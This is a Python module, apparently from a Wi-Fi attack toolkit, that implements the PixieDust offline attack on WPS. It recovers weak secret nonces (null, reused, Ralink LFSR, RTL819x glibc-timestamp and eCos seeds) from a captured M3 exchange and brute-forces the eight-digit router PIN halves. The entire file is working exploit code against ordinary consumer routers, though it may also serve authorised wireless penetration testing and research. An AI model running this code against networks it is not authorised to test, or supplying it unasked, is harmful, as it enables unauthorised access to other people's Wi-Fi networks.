"""Native PixieDust offline PIN recovery: tries the weak-entropy cases of the WPS M3 secret
nonces (null, nonce-reuse, Ralink LFSR, RTL819x glibc timestamp) and brute-forces the PIN halves
offline. Pure/CPU-bound and self-contained, so a caller can run it in a worker process.
"""

from __future__ import annotations

import hashlib
import time
from dataclasses import dataclass
from enum import Enum, auto
from typing import Iterable, List, Optional, Tuple

from wifit3.campaigns.wps import pixie_native, pixie_prng
from wifit3.dot11.wsc import crypto as wc


class PixieMode(Enum):
    NULL_SECRET = auto()
    STATIC_SECRET = auto()
    RALINK = auto()
    RTL819X = auto()
    ECOS_SIMPLE = auto()   # experimental; not in DEFAULT_MODES (the seed sweep is 2^25)


# The bundled pixiewps library names its modes as strings.
_NATIVE_NAMES = {
    PixieMode.NULL_SECRET: "null",
    PixieMode.STATIC_SECRET: "static",
    PixieMode.RALINK: "ralink",
    PixieMode.RTL819X: "rtl819x",
    PixieMode.ECOS_SIMPLE: "ecos",
}


@dataclass(frozen=True)
class PixieBundle:
    pke: bytes
    pkr: bytes
    e_hash1: bytes
    e_hash2: bytes
    e_nonce: bytes
    authkey: bytes
    enrollee_mac: bytes | None = None


@dataclass(frozen=True)
class PixieResult:
    pin: str | None = None
    mode: PixieMode | None = None
    found: bool = False
    # A proven first PIN half, set when PixieDust pinned P1 but not P2 (RTL819x E-S2 seed out of
    # range): the caller locks it and finishes the second half online. See campaigns/pin.py.
    first_half: str | None = None


@dataclass(frozen=True)
class _Found:
    """One mode's outcome: a full ``pin``, a proven ``first_half`` only, or neither."""
    pin: Optional[str] = None
    first_half: Optional[str] = None


SecretPair = tuple[bytes, bytes]

NULL_SECRET_PAIR: SecretPair = (b"\x00" * wc.SECRET_NONCE_LEN, b"\x00" * wc.SECRET_NONCE_LEN)

# All modes, in the order a live capture should try them: the two instant table lookups, the
# deterministic Ralink reconstruction, then the (bounded) RTL819x timestamp search.
DEFAULT_MODES = (
    PixieMode.NULL_SECRET, PixieMode.STATIC_SECRET, PixieMode.RALINK, PixieMode.RTL819X,
)

# RTL819x: E-S1's seed lies within this many seconds of the nonce seed, E-S2's a few seconds after.
_RTL_ES1_SPAN = 600
_RTL_ES2_SPAN = 10
# Default nonce-seed search: +/- a day around now (the enrollee seeds glibc random() from time()).
_RTL_WINDOW_SEC = 86400
# eCos simple: top 7 seed bits come from the nonce, leaving a 25-bit sweep.
_ECOS_MAX_COUNTER = 0x02000000


class _HalfOracle:
    """Per-recovery PIN-half PSK cache plus the HMAC state shared by every candidate.

    A half's PSK depends only on the AuthKey, so it is built once and reused
    across every candidate secret nonce (the RTL819x win).  The HMAC key
    schedule is expanded once as well: the 10,000-value sweeps used to spend
    most of their time rebuilding the same two key blocks for each guess.
    """

    def __init__(self, bundle: PixieBundle):
        self.bundle = bundle
        key = bundle.authkey
        if len(key) > 64:
            key = hashlib.sha256(key).digest()
        key = key + b"\x00" * (64 - len(key))
        # HMAC pads, pre-XORed.  hashlib then hashes one buffer instead of
        # hmac.new() copying and padding the key on every single guess.
        self._ipad = bytes(b ^ 0x36 for b in key)
        self._opad = bytes(b ^ 0x5C for b in key)
        self._suffix = bundle.pke + bundle.pkr
        self.empty_psk = self._hmac(b"")[:wc.PSK_LEN]
        self._psk: List[bytes] = []

    def _hmac(self, message: bytes) -> bytes:
        inner = hashlib.sha256(self._ipad + message).digest()
        return hashlib.sha256(self._opad + inner).digest()

    def base(self, secret_nonce: bytes):
        """The inner-hash state after the HMAC pad and the secret nonce."""
        return hashlib.sha256(self._ipad + secret_nonce)

    def psk(self, value: int) -> bytes:
        """first16(HMAC_AuthKey("%04d")) for a 4-digit half; built lazily and shared by P1 and P2
        (a half's PSK is the HMAC of its digits, the same whichever half it is)."""
        while len(self._psk) <= value:
            half = f"{len(self._psk):04d}".encode("ascii")
            self._psk.append(self._hmac(half)[:wc.PSK_LEN])
        return self._psk[value]

    def matches(self, secret_nonce: bytes, psk: bytes, expected_hash: bytes) -> bool:
        """Does ``psk`` under ``secret_nonce`` reproduce the captured E-Hash?"""
        got = self._hmac(secret_nonce + psk + self._suffix)
        return got == expected_hash


def recover_pin(
    bundle: PixieBundle,
    modes: Iterable[PixieMode] = DEFAULT_MODES,
    static_secrets: Iterable[SecretPair] = (),
    rtl_window: Optional[Tuple[int, int]] = None,
    ecos_max_counter: int = _ECOS_MAX_COUNTER,
    deep: bool = False,
) -> PixieResult:
    """Try each PixieDust ``mode`` against a captured M3 ``bundle``; the first full PIN wins. If no
    mode yields a full PIN but one proved a first half, that half is returned to finish online."""
    oracle = _HalfOracle(bundle)
    partial: Optional[Tuple[str, PixieMode]] = None
    secret_pairs = tuple(static_secrets)
    for mode in modes:
        found = _recover_one(oracle, mode, secret_pairs, rtl_window, ecos_max_counter, deep)
        if found.pin is not None:
            return PixieResult(pin=found.pin, mode=mode, found=True)
        if found.first_half is not None and partial is None:
            partial = (found.first_half, mode)
    if partial is not None:
        return PixieResult(first_half=partial[0], mode=partial[1])
    return PixieResult()


def _native_attempt(bundle: PixieBundle, mode: PixieMode, deep: bool) -> Optional[_Found]:
    """Run one mode through the bundled pixiewps library; None means "use Python"."""
    name = _NATIVE_NAMES.get(mode)
    if name is None:
        return None
    result = pixie_native.crack(
        bundle.pke, bundle.pkr, bundle.e_hash1, bundle.e_hash2,
        bundle.e_nonce, bundle.authkey, name, deep=deep,
    )
    if result is None:
        return None
    if result["found"]:
        return _Found(pin=result["pin"])
    return _Found()


def _recover_one(
    oracle: _HalfOracle, mode: PixieMode, static_secrets: Tuple[SecretPair, ...],
    rtl_window: Optional[Tuple[int, int]], ecos_max_counter: int, deep: bool = False,
) -> _Found:
    # The native library is the same C code OneShot runs; only the paths it
    # cannot express (caller-supplied secret pairs, a custom timestamp window,
    # a shortened eCos sweep) stay in Python.
    if not static_secrets and rtl_window is None and ecos_max_counter == _ECOS_MAX_COUNTER:
        native = _native_attempt(oracle.bundle, mode, deep)
        if native is not None:
            return native
    if mode is PixieMode.NULL_SECRET:
        return _Found(pin=_recover_with_secret_pair(oracle, NULL_SECRET_PAIR))
    if mode is PixieMode.STATIC_SECRET:
        for pair in (static_secrets or _static_secret_pairs(oracle.bundle)):
            pin = _recover_with_secret_pair(oracle, pair)
            if pin is not None:
                return _Found(pin=pin)
        return _Found()
    if mode is PixieMode.RALINK:
        return _Found(pin=_recover_ralink(oracle))
    if mode is PixieMode.RTL819X:
        return _recover_rtl819x(oracle, rtl_window)
    if mode is PixieMode.ECOS_SIMPLE:
        return _Found(pin=_recover_ecos_simple(oracle, ecos_max_counter))
    return _Found()


def _static_secret_pairs(bundle: PixieBundle) -> Tuple[SecretPair, ...]:
    """Known constant secret pairs. Some enrollees reuse the Enrollee nonce as both secrets."""
    nonce = bundle.e_nonce
    if nonce and len(nonce) == wc.SECRET_NONCE_LEN:
        return ((nonce, nonce),)
    return ()


def _recover_ralink(oracle: _HalfOracle) -> Optional[str]:
    """Ralink/MediaTek: rebuild E-S1/E-S2 from the nonce's LFSR state, then brute the PIN halves.

    Two layouts exist: most firmware draws the secret nonces *before* the
    enrollee nonce, but some Ralink/MediaTek builds (Askey RT2860) redraw them
    after the exchange starts.  Pixiewps tries both; so do we.
    """
    for recover in (pixie_prng.ralink_recover, pixie_prng.ralink_recover_forward):
        secrets = recover(oracle.bundle.e_nonce)
        if secrets is None:
            continue
        pin = _recover_with_secret_pair(oracle, secrets)
        if pin is not None:
            return pin
    return None


def _recover_ecos_simple(oracle: _HalfOracle, max_counter: int) -> Optional[str]:
    """eCos "simple" (experimental): sweep the 25-bit seed for E-S1/E-S2, then brute the halves."""
    secrets = pixie_prng.ecos_simple_recover(oracle.bundle.e_nonce, max_counter)
    if secrets is None:
        return None
    return _recover_with_secret_pair(oracle, secrets)


def _recover_rtl819x(oracle: _HalfOracle, rtl_window: Optional[Tuple[int, int]]) -> _Found:
    """RTL819x: find the glibc timestamp seed behind the nonce, then the nearby seeds for E-S1 and
    E-S2. A first half proved against E-Hash1 escapes as a partial even if E-S2's seed is missed."""
    nonce = oracle.bundle.e_nonce
    if len(nonce) != wc.SECRET_NONCE_LEN:
        return _Found()
    # glibc random() is 31-bit, so each 4-byte word of a genuine RTL819x nonce has its top bit clear.
    if nonce[0] & 0x80 or nonce[4] & 0x80 or nonce[8] & 0x80 or nonce[12] & 0x80:
        return _Found()
    # Pixiewps searches the whole +/-1 day window, newest seed first.  The
    # nonce is generated seconds before the exchange, so scan that part of the
    # window first; the far-future half is only needed for an AP whose clock is
    # badly ahead, and costs the same if it is reached.
    if rtl_window is not None:
        windows = (rtl_window,)
    else:
        now = int(time.time())
        windows = (
            (now + 300, now - _RTL_WINDOW_SEC),
            (now + _RTL_WINDOW_SEC, now + 301),
        )
    nonce_seed: Optional[int] = None
    for start, end in windows:
        nonce_seed = pixie_prng.find_glibc_nonce_seed(nonce, start, end)
        if nonce_seed is not None:
            break
    if nonce_seed is None:
        return _Found()

    first4: Optional[str] = None
    s1_seed = nonce_seed
    for dist in range(_RTL_ES1_SPAN + 1):
        candidates = (nonce_seed,) if dist == 0 else (nonce_seed + dist, nonce_seed - dist)
        for cand in candidates:
            found = _find_first_half(oracle, pixie_prng.glibc_nonce(cand))
            if found is not None:
                first4, s1_seed = found, cand
                break
        if first4 is not None:
            break
    if first4 is None:
        return _Found()

    for j in range(_RTL_ES2_SPAN):
        pin = _find_second_half(oracle, pixie_prng.glibc_nonce(s1_seed + j), first4)
        if pin is not None:
            return _Found(pin=pin)
    return _Found(first_half=first4)


def _recover_with_secret_pair(oracle: _HalfOracle, secret_pair: SecretPair) -> Optional[str]:
    e_s1, e_s2 = secret_pair
    first4 = _find_first_half(oracle, e_s1)
    if first4 is None:
        return None
    return _find_second_half(oracle, e_s2, first4)


def _find_first_half(oracle: _HalfOracle, e_s1: bytes) -> Optional[str]:
    """The 4-digit P1 whose PSK1 reproduces E-Hash1, or "" for a zero-length device password."""
    expected = oracle.bundle.e_hash1
    opad = oracle._opad
    suffix = oracle._suffix
    base = oracle.base(e_s1)
    psk = oracle.psk

    head = base.copy()
    head.update(oracle.empty_psk)
    head.update(suffix)
    if hashlib.sha256(opad + head.digest()).digest() == expected:
        return ""

    for value in range(10_000):
        inner = base.copy()
        inner.update(psk(value))
        inner.update(suffix)
        if hashlib.sha256(opad + inner.digest()).digest() == expected:
            return f"{value:04d}"
    return None


def _find_second_half(oracle: _HalfOracle, e_s2: bytes, first4: str) -> Optional[str]:
    """The full PIN completing ``first4`` whose PSK2 reproduces E-Hash2.

    Every 4-digit tail is tried, not only the 1,000 checksum-valid ones, because
    some APs accept a PIN whose 8th digit is wrong.  The valid tails go first:
    that is where a real PIN almost always is, so the usual case is ten times
    cheaper, matching pixiewps' ``crack_second_half``.
    """
    expected = oracle.bundle.e_hash2
    opad = oracle._opad
    suffix = oracle._suffix
    base = oracle.base(e_s2)
    psk = oracle.psk

    def hit(value: int) -> bool:
        inner = base.copy()
        inner.update(psk(value))
        inner.update(suffix)
        return hashlib.sha256(opad + inner.digest()).digest() == expected

    if not first4:
        # An empty device password: E-Hash1 and E-Hash2 both use the empty PSK.
        head = base.copy()
        head.update(oracle.empty_psk)
        head.update(suffix)
        if hashlib.sha256(opad + head.digest()).digest() == expected:
            return first4
        for value in range(10_000):
            if hit(value):
                return f"{value:04d}"
        return None

    first = int(first4)
    valid = set()
    for middle in range(1_000):
        value = middle * 10 + wc.pin_checksum(first * 1_000 + middle)
        valid.add(value)
        if hit(value):
            return f"{first4}{value:04d}"
    for value in range(10_000):
        if value in valid:
            continue
        if hit(value):
            return f"{first4}{value:04d}"
    return None
